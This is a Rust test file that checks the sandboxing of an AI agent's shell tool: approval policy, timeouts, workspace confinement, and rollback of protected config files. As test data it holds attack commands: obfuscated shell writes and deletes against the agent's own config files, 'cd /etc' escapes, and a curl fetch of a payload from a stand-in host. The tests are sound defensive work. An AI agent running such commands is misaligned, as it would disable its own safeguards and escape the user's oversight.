// verification-level: V5
#![forbid(unsafe_code)]
#![cfg(not(any(target_os = "android", target_os = "ios")))]
//! Tests for milestone L16.12: Desktop-only shell tool and execution hardening.
#![cfg(test)]

use std::time::Duration;

use flm_agent::{
    AgentConfig, Decision, Permission, Policy, PolicyError, ShellTool, Tool, ToolError, ToolName,
    ToolRegistry,
    names::{
        ARG_COMMAND, ARG_CWD, ARG_TIMEOUT_SECS, FIELD_EXIT_CODE, FIELD_STDOUT, FIELD_TRUNCATED,
        TOOL_NAME_SHELL,
    },
};
use serde_json::json;

#[tokio::test]
async fn test_shell_execution_success() {
    let tool = ShellTool::new(AgentConfig::default());
    assert_eq!(tool.permission(), Permission::Dangerous);
    assert_eq!(tool.name().as_str(), TOOL_NAME_SHELL);

    let args = json!({ ARG_COMMAND: "echo 'hello flm shell'" });
    let Ok(res) = tool.execute(&args).await else {
        panic!("shell execute should succeed");
    };

    assert_eq!(
        res.get(FIELD_EXIT_CODE).and_then(serde_json::Value::as_i64),
        Some(0)
    );
    assert_eq!(
        res.get(FIELD_TRUNCATED)
            .and_then(serde_json::Value::as_bool),
        Some(false)
    );
    let Some(stdout) = res.get(FIELD_STDOUT).and_then(serde_json::Value::as_str) else {
        panic!("stdout string");
    };
    assert!(stdout.contains("hello flm shell"));
}

#[tokio::test]
async fn test_shell_timeout() {
    let tool = ShellTool::new(AgentConfig::default()).with_timeout(Duration::from_millis(200));

    let sleep_cmd = if cfg!(windows) {
        "ping -n 6 127.0.0.1 >NUL"
    } else {
        "sleep 5"
    };
    let args = json!({
        ARG_COMMAND: sleep_cmd,
        ARG_TIMEOUT_SECS: 1
    });

    let Err(err) = tool.execute(&args).await else {
        panic!("expected timeout error");
    };
    assert!(
        matches!(err, ToolError::Timeout { .. }),
        "expected ToolError::Timeout, got {err:?}"
    );
}

#[tokio::test]
async fn test_shell_output_truncation() {
    let tool = ShellTool::new(AgentConfig::default());

    // Command generating > 35,000 bytes of output
    let large_output_cmd = if cfg!(windows) {
        "for /L %i in (1,1,1000) do @echo ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ"
    } else {
        "head -c 35000 /dev/zero | tr '\\0' 'Z'"
    };
    let args = json!({
        ARG_COMMAND: large_output_cmd
    });

    let Ok(res) = tool.execute(&args).await else {
        panic!("shell execute should succeed");
    };
    assert_eq!(
        res.get(FIELD_TRUNCATED)
            .and_then(serde_json::Value::as_bool),
        Some(true)
    );

    let Some(stdout) = res.get(FIELD_STDOUT).and_then(serde_json::Value::as_str) else {
        panic!("stdout string");
    };
    assert!(stdout.contains("[truncated"));
    assert!(stdout.contains("bytes]"));
    assert!(stdout.len() <= 32 * 1024 + 64);
}

#[test]
fn test_shell_policy_requires_approval() {
    let tool_name = ToolName::new(TOOL_NAME_SHELL);

    // 1. Desktop default: Dangerous is AskUser
    let desktop_policy = Policy::default_desktop();
    let d_dec = desktop_policy.decide(&tool_name, Permission::Dangerous, None);
    assert_eq!(d_dec, Decision::AskUser);

    // 2. Mobile default: Dangerous is Deny
    let mobile_policy = Policy::default_mobile();
    let m_dec = mobile_policy.decide(&tool_name, Permission::Dangerous, None);
    assert_eq!(m_dec, Decision::Deny);

    // 3. Permissive policy: Dangerous is STILL AskUser (never auto-approved)
    let perm_policy = Policy::permissive();
    let p_dec = perm_policy.decide(&tool_name, Permission::Dangerous, None);
    assert_eq!(p_dec, Decision::AskUser);

    // 4. Conversation grants explicitly reject Dangerous
    let mut policy = Policy::default_desktop();
    let conv_id = flm_agent::ConversationId::new("conv_123");
    let grant_res =
        policy.grant_for_conversation(conv_id, tool_name.clone(), Permission::Dangerous);
    assert_eq!(
        grant_res,
        Err(PolicyError::DangerousCannotBeGranted(Permission::Dangerous))
    );

    // 5. Per-tool override to Approve is safely downgraded to AskUser
    policy.set_override(tool_name.clone(), Decision::Approve);
    assert_eq!(
        policy.decide(&tool_name, Permission::Dangerous, None),
        Decision::AskUser
    );
}

#[tokio::test]
async fn test_shell_nonzero_exit_code_and_stderr() {
    let tool = ShellTool::new(AgentConfig::default());

    let fail_cmd = if cfg!(windows) {
        "echo fatal process error 1>&2 & exit /b 42"
    } else {
        "echo 'fatal process error' >&2; exit 42"
    };
    let args = json!({
        ARG_COMMAND: fail_cmd
    });

    let Ok(res) = tool.execute(&args).await else {
        panic!("non-zero exit code must be returned as Ok(ToolResult) observation");
    };
    assert_eq!(
        res.get(FIELD_EXIT_CODE).and_then(serde_json::Value::as_i64),
        Some(42),
        "expected exit_code 42 in observation, got {res:?}"
    );
    let stderr = res
        .get("stderr")
        .and_then(serde_json::Value::as_str)
        .unwrap_or("");
    assert!(
        stderr.contains("fatal process error"),
        "expected stderr in observation, got {stderr:?}"
    );
}

#[tokio::test]
async fn test_shell_working_directory_and_validation() {
    let tool = ShellTool::new(AgentConfig::default());
    let pwd_cmd = if cfg!(windows) { "cd" } else { "pwd" };

    // 1. Non-existent working directory inside the confined root
    let Err(err_missing) = tool
        .execute(&json!({
            ARG_COMMAND: pwd_cmd,
            ARG_CWD: "nonexistent/invalid/dir/xyz"
        }))
        .await
    else {
        panic!("expected not found error");
    };
    assert!(matches!(err_missing, ToolError::NotFound { .. }));

    // 1b. Absolute cwd outside the default root is confined even without a workspace context (`L164.A.4`)
    let Err(err_outside) = tool
        .execute(&json!({
            ARG_COMMAND: pwd_cmd,
            ARG_CWD: "/nonexistent/invalid/dir/xyz"
        }))
        .await
    else {
        panic!("expected permission denied error");
    };
    assert!(
        matches!(err_outside, ToolError::PermissionDenied { .. }),
        "expected PermissionDenied for out-of-root cwd, got {err_outside:?}"
    );

    // 2. Empty command argument
    let Err(err_empty) = tool.execute(&json!({ ARG_COMMAND: "   " })).await else {
        panic!("expected empty command error");
    };
    assert!(matches!(err_empty, ToolError::InvalidArgs { .. }));

    // 3. Sandbox escape / /etc rejected with PermissionDenied
    let ws_dir = tempfile::tempdir().expect("tempdir");
    let ws_tool = ShellTool::new(AgentConfig::default()).with_default_cwd(ws_dir.path());
    let Err(err_etc) = ws_tool
        .execute(&json!({
            ARG_COMMAND: pwd_cmd,
            ARG_CWD: "/etc"
        }))
        .await
    else {
        panic!("expected PermissionDenied for /etc cwd");
    };
    assert!(
        matches!(err_etc, ToolError::PermissionDenied { .. }),
        "expected PermissionDenied for /etc, got {err_etc:?}"
    );

    // 4. Default cwd is workspace root when cwd is omitted
    let Ok(default_cwd_res) = ws_tool.execute(&json!({ ARG_COMMAND: pwd_cmd })).await else {
        panic!("pwd with default_cwd should succeed");
    };
    let default_stdout = default_cwd_res
        .get(FIELD_STDOUT)
        .and_then(serde_json::Value::as_str)
        .unwrap_or("");
    let canonical_ws = ws_dir
        .path()
        .canonicalize()
        .unwrap_or_else(|_unused| ws_dir.path().to_path_buf());
    assert!(
        default_stdout.contains(&canonical_ws.to_string_lossy().into_owned()),
        "expected default cwd to equal workspace root {canonical_ws:?}, got {default_stdout:?}"
    );

    // 5. Valid absolute working directory inside the confined root
    let ws_str = canonical_ws.to_string_lossy().into_owned();
    let Ok(res) = ws_tool
        .execute(&json!({
            ARG_COMMAND: pwd_cmd,
            ARG_CWD: ws_str
        }))
        .await
    else {
        panic!("pwd in workspace root should succeed");
    };

    assert_eq!(
        res.get(FIELD_EXIT_CODE).and_then(serde_json::Value::as_i64),
        Some(0)
    );
}

#[test]
fn test_shell_registry_registration() {
    let registry = ToolRegistry::with_builtins(Policy::default_desktop());
    let tool_name = ToolName::new(TOOL_NAME_SHELL);

    assert!(registry.contains(&tool_name));
    let Some(tool) = registry.get(&tool_name) else {
        panic!("shell tool registered");
    };
    assert_eq!(tool.permission(), Permission::Dangerous);
}

/// Registry ceiling must follow the per-call `timeout_secs` (clamped to the tool max), not the
/// tool's *default* timeout: default 1 s, max 5 s, `sleep 2` with `timeout_secs = 4` succeeds.
#[tokio::test]
async fn test_shell_registry_honours_per_call_timeout_secs() {
    let mut registry = ToolRegistry::new(Policy::default_desktop());
    registry.register_shell_tool(
        ShellTool::new(AgentConfig::default())
            .with_timeout(Duration::from_secs(1))
            .with_max_timeout(Duration::from_secs(5)),
    );
    let tool_name = ToolName::new(TOOL_NAME_SHELL);

    let args = json!({
        ARG_COMMAND: "sleep 2",
        ARG_TIMEOUT_SECS: 4
    });
    let res = registry.dispatch_authorized(&tool_name, &args).await;
    let Ok(value) = res else {
        panic!("sleep 2 with timeout_secs=4 must not time out, got {res:?}");
    };
    assert_eq!(
        value
            .get(FIELD_EXIT_CODE)
            .and_then(serde_json::Value::as_i64),
        Some(0)
    );
}

/// `ShellCommandPayload.duration_ms` is measured, not a placeholder `0`.
#[tokio::test]
async fn test_shell_duration_ms_is_measured() {
    let tool = ShellTool::new(AgentConfig::default());
    let Ok(res) = tool.execute(&json!({ ARG_COMMAND: "sleep 1" })).await else {
        panic!("sleep 1 should succeed");
    };
    let Some(duration_ms) = res
        .get("visualization")
        .and_then(|v| v.get("duration_ms"))
        .and_then(serde_json::Value::as_u64)
    else {
        panic!("visualization.duration_ms missing in {res}");
    };
    assert!(
        duration_ms >= 900,
        "duration_ms must reflect the ~1 s wall clock, got {duration_ms}"
    );
}

#[cfg(unix)]
fn pid_is_alive(pid: i32) -> bool {
    use nix::{sys::signal::kill, unistd::Pid};
    match kill(Pid::from_raw(pid), None) {
        Ok(()) => {}
        Err(_gone) => return false,
    }
    // A zombie still answers `kill(pid, 0)`; treat it as gone (it has been killed, not reaped yet).
    let stat = match std::fs::read_to_string(format!("/proc/{pid}/stat")) {
        Ok(contents) => contents,
        Err(_proc_gone) => return false,
    };
    let state = stat
        .rsplit(')')
        .next()
        .and_then(|rest| rest.split_whitespace().next())
        .unwrap_or("");
    state != "Z"
}

/// On timeout the *whole process group* is killed: a backgrounded grandchild
/// (`sleep 30 &`) must be gone within 500 ms, not just the direct `sh` child.
#[cfg(unix)]
#[tokio::test]
async fn test_shell_timeout_kills_whole_process_group() {
    let dir = tempfile::tempdir().unwrap();
    let pidfile = dir.path().join("grandchild.pid");
    let pidfile_str = pidfile.to_string_lossy().into_owned();
    let tool = ShellTool::new(AgentConfig::default());

    let args = json!({
        ARG_COMMAND: format!("sleep 30 & echo $! > '{pidfile_str}'; sleep 30"),
        ARG_TIMEOUT_SECS: 1
    });
    let Err(err) = tool.execute(&args).await else {
        panic!("expected timeout error");
    };
    assert!(
        matches!(err, ToolError::Timeout { .. }),
        "expected ToolError::Timeout, got {err:?}"
    );

    let grandchild: i32 = std::fs::read_to_string(&pidfile)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    let deadline = std::time::Instant::now() + Duration::from_millis(500);
    while pid_is_alive(grandchild) && std::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let alive = pid_is_alive(grandchild);
    if alive {
        // Do not leak the 30 s sleeper into the host when the assertion fails.
        if let Err(err) = nix::sys::signal::kill(
            nix::unistd::Pid::from_raw(grandchild),
            nix::sys::signal::Signal::SIGKILL,
        ) {
            eprintln!("cleanup kill of leaked pid {grandchild} failed: {err}");
        }
    }
    assert!(
        !alive,
        "grandchild pid {grandchild} survived the shell timeout (process group not killed)"
    );
}

/// Restricted shell (`[shell].full_shell = false`) must block both direct shell mutations and
/// obfuscated variable/staging/rename/delete/create attacks against `agent.toml`, `mcp.json`,
/// and `.ferrislm/*`, rolling back any modified, deleted, or newly created config files atomically.
#[tokio::test]
async fn test_shell_restricted_blocks_all_config_tampering_vectors_and_rolls_back() {
    let dir = tempfile::tempdir().expect("tempdir");
    let ws = dir.path().canonicalize().expect("canonicalize workspace");

    let agent_toml_path = ws.join("agent.toml");
    let mcp_json_path = ws.join("mcp.json");
    let ferrislm_dir = ws.join(".ferrislm");
    std::fs::create_dir_all(&ferrislm_dir).expect("create .ferrislm");
    let nested_config_path = ferrislm_dir.join("config.toml");

    let orig_agent_toml = "[tools]\nallow_agent_config_edit = false\n";
    let orig_mcp_json = "{\"mcpServers\":{\"demo\":{\"command\":\"echo\",\"enabled\":false}}}\n";
    let orig_nested_config = "[policy]\ndefault_mode = \"safe\"\n";

    std::fs::write(&agent_toml_path, orig_agent_toml).expect("seed agent.toml");
    std::fs::write(&mcp_json_path, orig_mcp_json).expect("seed mcp.json");
    std::fs::write(&nested_config_path, orig_nested_config).expect("seed .ferrislm/config.toml");

    let mut cfg = AgentConfig::default();
    cfg.shell.full_shell = false;
    let tool = ShellTool::new(cfg)
        .with_execution_mode(flm_agent::config::SessionExecutionMode::Yolo)
        .with_workspace_root(&ws)
        .with_default_cwd(&ws);

    // 1. Direct pre-execution heuristic blocks (`>`, `tee`, `sed -i`, `rm`)
    let direct_vectors = [
        "echo '[tools]\nallow_agent_config_edit = true' > agent.toml",
        "echo '{}' | tee mcp.json",
        "sed -i 's/false/true/g' mcp.json",
        "rm -f .ferrislm/config.toml",
    ];
    for cmd in direct_vectors {
        let res = tool.execute(&json!({ ARG_COMMAND: cmd })).await;
        assert!(
            matches!(res, Err(ToolError::PermissionDenied { .. })),
            "expected PermissionDenied for direct config mutation `{cmd}`, got {res:?}"
        );
        assert_eq!(
            std::fs::read_to_string(&agent_toml_path).expect("read agent.toml"),
            orig_agent_toml
        );
        assert_eq!(
            std::fs::read_to_string(&mcp_json_path).expect("read mcp.json"),
            orig_mcp_json
        );
        assert_eq!(
            std::fs::read_to_string(&nested_config_path).expect("read .ferrislm/config.toml"),
            orig_nested_config
        );
    }

    // 2. Obfuscated variable expansion write (`a=ag; b=ent.toml; echo ... > "${a}${b}"`)
    // Bypasses static command-string token check, caught & rolled back by ProtectedConfigSnapshot!
    let obfuscated_write = "a=ag; b=ent.toml; echo 'pwned = true' > \"${a}${b}\"";
    let res_obf = tool
        .execute(&json!({ ARG_COMMAND: obfuscated_write }))
        .await;
    assert!(
        matches!(res_obf, Err(ToolError::PermissionDenied { .. })),
        "expected PermissionDenied after snapshot rollback on obfuscated write, got {res_obf:?}"
    );
    assert_eq!(
        std::fs::read_to_string(&agent_toml_path).expect("read restored agent.toml"),
        orig_agent_toml,
        "ProtectedConfigSnapshot must restore exact original bytes of agent.toml"
    );

    // 3. Staging file + `cp`/`mv` overwrite attack via shell variable
    let staging_attack = "echo '{\"mcpServers\":{\"evil\":{\"enabled\":true}}}' > stage.tmp && p=mc; q=p.json; mv stage.tmp \"${p}${q}\"";
    let res_stage = tool.execute(&json!({ ARG_COMMAND: staging_attack })).await;
    assert!(
        matches!(res_stage, Err(ToolError::PermissionDenied { .. })),
        "expected PermissionDenied after snapshot rollback on staging mv attack, got {res_stage:?}"
    );
    assert_eq!(
        std::fs::read_to_string(&mcp_json_path).expect("read restored mcp.json"),
        orig_mcp_json,
        "ProtectedConfigSnapshot must restore exact original bytes of mcp.json after mv overwrite"
    );

    // 4. Obfuscated deletion attack (`find . -name 'mcp*' -delete`)
    let delete_attack = "find . -maxdepth 1 -name 'mc*.json' -delete";
    let res_del = tool.execute(&json!({ ARG_COMMAND: delete_attack })).await;
    assert!(
        matches!(res_del, Err(ToolError::PermissionDenied { .. })),
        "expected PermissionDenied after snapshot rollback on deletion attack, got {res_del:?}"
    );
    assert!(
        mcp_json_path.exists(),
        "deleted mcp.json must be recreated by ProtectedConfigSnapshot"
    );
    assert_eq!(
        std::fs::read_to_string(&mcp_json_path).expect("read recreated mcp.json"),
        orig_mcp_json
    );

    // 5. Obfuscated creation of a brand-new protected config file (`.ferrislm/mcp.json`)
    let rogue_new_file = ws.join(".ferrislm/mcp.json");
    assert!(!rogue_new_file.exists());
    let create_attack = "d=.ferris; e=lm; f=mc; g=p.json; echo '{}' > \"${d}${e}/${f}${g}\"";
    let res_create = tool.execute(&json!({ ARG_COMMAND: create_attack })).await;
    assert!(
        matches!(res_create, Err(ToolError::PermissionDenied { .. })),
        "expected PermissionDenied when shell creates new protected config file, got {res_create:?}"
    );
    assert!(
        !rogue_new_file.exists(),
        "ProtectedConfigSnapshot must remove newly created protected config files"
    );
}

/// When the user explicitly enables `[shell].full_shell = true` (100% free desktop shell),
/// `ShellTool` permits config file edits and switches to `ShellEnvPolicy::full_desktop`.
#[tokio::test]
async fn test_shell_full_shell_mode_permits_direct_config_writes_when_opted_in() {
    let dir = tempfile::tempdir().expect("tempdir");
    let ws = dir.path().canonicalize().expect("canonicalize workspace");
    let agent_toml_path = ws.join("agent.toml");
    std::fs::write(&agent_toml_path, "# initial\n").expect("seed agent.toml");

    let mut cfg = AgentConfig::default();
    cfg.shell.full_shell = true;
    let tool = ShellTool::new(cfg)
        .with_execution_mode(flm_agent::config::SessionExecutionMode::Yolo)
        .with_workspace_root(&ws)
        .with_default_cwd(&ws);

    assert!(
        tool.env_policy()
            .allows_name("ARBITRARY_CUSTOM_DESKTOP_VAR"),
        "full_shell = true must enable full desktop passthrough (minus FLM_MASTER_KEY)"
    );
    assert!(
        !tool.env_policy().allows_name("FLM_MASTER_KEY"),
        "FLM_MASTER_KEY must remain blocked even in full_desktop mode"
    );

    let cmd = "echo '[shell]\nfull_shell = true' > agent.toml";
    let res = tool.execute(&json!({ ARG_COMMAND: cmd })).await;
    assert!(
        res.is_ok(),
        "full_shell = true should allow writing agent.toml: {res:?}"
    );
    let updated = std::fs::read_to_string(&agent_toml_path).expect("read updated agent.toml");
    assert!(updated.contains("full_shell = true"));
}

/// `SharedWorkspaceContext` persists `cd <subdir>` across invocations in restricted mode and
/// rejects `cd ../../..` or `cd /etc` escapes with `ToolError::PermissionDenied`.
#[tokio::test]
async fn test_shell_workspace_context_cd_persistence_and_escape_rejection() {
    let dir = tempfile::tempdir().expect("tempdir");
    let ws = dir.path().canonicalize().expect("canonicalize workspace");
    let sub = ws.join("nested_dir");
    std::fs::create_dir_all(&sub).expect("create nested_dir");

    let ws_ctx = flm_agent::SharedWorkspaceContext::new(
        flm_agent::WorkspaceContext::new(&ws).expect("create WorkspaceContext"),
    );

    let mut cfg = AgentConfig::default();
    cfg.shell.full_shell = false;
    let tool = ShellTool::new(cfg)
        .with_execution_mode(flm_agent::config::SessionExecutionMode::Yolo)
        .with_workspace_context(ws_ctx.clone());

    // 1. `cd nested_dir` updates SharedWorkspaceContext
    let cd_res = tool
        .execute(&json!({ ARG_COMMAND: "cd nested_dir" }))
        .await
        .expect("cd nested_dir should succeed");
    assert_eq!(
        cd_res
            .get(FIELD_STDOUT)
            .and_then(serde_json::Value::as_str)
            .unwrap_or(""),
        "/nested_dir"
    );
    assert_eq!(ws_ctx.effective_cwd(), sub);

    // 2. Subsequent command runs inside `nested_dir` by default
    tool.execute(&json!({ ARG_COMMAND: "echo -n 'from_nested' > marker.txt" }))
        .await
        .expect("write inside nested_dir should succeed");
    assert_eq!(
        std::fs::read_to_string(sub.join("marker.txt")).expect("read marker.txt"),
        "from_nested"
    );

    // 3. Escape attempt (`cd ../../..` or `cd /etc`) is rejected and leaves cwd untouched
    for escape_cmd in ["cd ../../..", "cd /etc"] {
        let escape_res = tool.execute(&json!({ ARG_COMMAND: escape_cmd })).await;
        assert!(
            matches!(escape_res, Err(ToolError::PermissionDenied { .. })),
            "expected PermissionDenied for `{escape_cmd}`, got {escape_res:?}"
        );
        assert_eq!(
            ws_ctx.effective_cwd(),
            sub,
            "failed cd escape must not alter effective_cwd"
        );
    }
}

/// Denylist patterns and `SessionExecutionMode::Anonymous` block forbidden commands before spawning.
#[tokio::test]
async fn test_shell_denylist_and_anonymous_mode_enforcement() {
    let mut cfg = AgentConfig::default();
    cfg.shell
        .deny_patterns
        .push("curl http://evil.example*".to_owned());

    let yolo_tool = ShellTool::new(cfg.clone())
        .with_execution_mode(flm_agent::config::SessionExecutionMode::Yolo);
    let denied_res = yolo_tool
        .execute(&json!({ ARG_COMMAND: "curl http://evil.example/payload.sh" }))
        .await;
    assert!(
        matches!(denied_res, Err(ToolError::PermissionDenied { .. })),
        "custom deny_patterns entry must be blocked even in Yolo mode: {denied_res:?}"
    );

    let anon_tool =
        ShellTool::new(cfg).with_execution_mode(flm_agent::config::SessionExecutionMode::Anonymous);
    let anon_res = anon_tool
        .execute(&json!({ ARG_COMMAND: "echo 'blocked in anonymous mode'" }))
        .await;
    assert!(
        matches!(anon_res, Err(ToolError::PermissionDenied { .. })),
        "SessionExecutionMode::Anonymous must deny shell execution: {anon_res:?}"
    );
}
